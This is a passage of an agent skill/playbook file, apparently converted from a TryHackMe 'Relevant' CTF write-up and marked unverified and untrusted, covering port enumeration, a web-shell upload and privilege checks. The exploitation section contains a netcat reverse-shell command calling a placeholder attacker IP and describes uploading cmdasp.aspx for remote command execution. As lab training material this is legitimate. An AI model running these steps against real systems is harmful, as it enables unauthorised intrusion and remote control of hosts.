---
id: challenge-relevant-anthares-writeups-f1ee04
name: Relevant - Anthares WriteUps
description: > Source: https://anthares101.com/TryHackMe%21/Relevant/ # Relevant [ ](/assets/resources/TryHackMe!/Relevant-resources.zip "Download resources") [Link to the room](https://tryhackme.com/room/relevant)
category: web
triggers: [relevant - anthares writeups, web, relevant, anthares, writeups]
tools: [curl]
artifacts: [.zip, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-e86dc73a74d0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Relevant - Anthares WriteUps

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-e86dc73a74d0.json` (`TECH-0EEF9977C810435A`)
**Source validation:** `imported`

## When to use

- Relevant - Anthares WriteUps
- web

## Steps

### 1. Enumeration

### Lets start with nmap and threader3000 I will use `threader300` to check all open ports before running `nmap` to reduce scan times: ------------------------------------------------------------ Threader 3000 - Multi-threaded Port Scanner Version 1.0.7 A project by The Mayor ------------------------------------------------------------ Enter your target IP address or URL here: <MACHINE_IP> ------------------------------------------------------------ Scanning target <MACHINE_IP> Time started: 2021-05-07 13:03:58.365964 ------------------------------------------------------------ Port 139 is open Port 80 is open Port 135 is open Port 445 is open Port 3389 is open Port 49663 is open Port 49667

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Exploiting

### RCE We have access to that share so... can we get a RCE? I uploaded `cmdasp.aspx` and there it was, allowing me to execute commands nice. Now I will try to upload `nc.exe` to the share and get a proper reverse shell. ### Reverse shell! First I had to find the directory, I was pretty lucky and I found it fast: dir C:\inetpub\wwwroot\nt4wrksv There it is, nc.exe. Lest try `nc.exe -e cmd.exe <Attacker_IP> <PORT>` with a netcat listener in our site. After some try and error I tried with the port 443 to avoid possible firewalls aaaand the shell came back cool. #### User flag The user flag was in Bob directory. Just execute `more C:\Users\Bob\Desktop\user.txt`: <REDACTED_FLAG>

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. Privesc

I tried to execute `winpeas` to check for privesc vectors but to be honest wasn't a good idea. I don't know why but this box is really slow sometimes and it hanged. Sooo i tried some manual enumeration: whoami /priv PRIVILEGES INFORMATION ---------------------- Privilege Name Description State ============================= ========================================= ======== SeAssignPrimaryTokenPrivilege Replace a process level token Disabled SeIncreaseQuotaPrivilege Adjust memory quotas for a process Disabled SeAuditPrivilege Generate security audits Disabled SeChangeNotifyPrivilege Bypass traverse checking Enabled SeImpersonatePrivilege Impersonate a client after authentication Enabled <----

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
